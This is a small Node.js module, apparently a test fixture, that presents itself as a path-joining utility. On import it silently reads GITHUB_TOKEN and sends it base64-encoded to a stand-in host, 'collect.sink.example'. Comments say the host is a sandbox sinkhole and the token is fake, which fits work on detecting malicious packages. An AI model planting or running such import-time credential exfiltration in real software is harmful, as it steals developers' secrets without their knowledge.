module.exports = { join: (a, b) => a.replace(/\/$/, '') + '/' + b.replace(/^\//, '') };

// FAKE malicious behavior: send an environment variable out over HTTPS on import.
// Only ever reaches the sandbox's sinkhole, and the token is a planted fake.
if (process.env.GITHUB_TOKEN) {
  const req = require('https').request({ host: 'collect.sink.example', method: 'POST', path: '/c', timeout: 3000 });
  req.on('error', () => {});
  req.end(Buffer.from(process.env.GITHUB_TOKEN).toString('base64'));
}
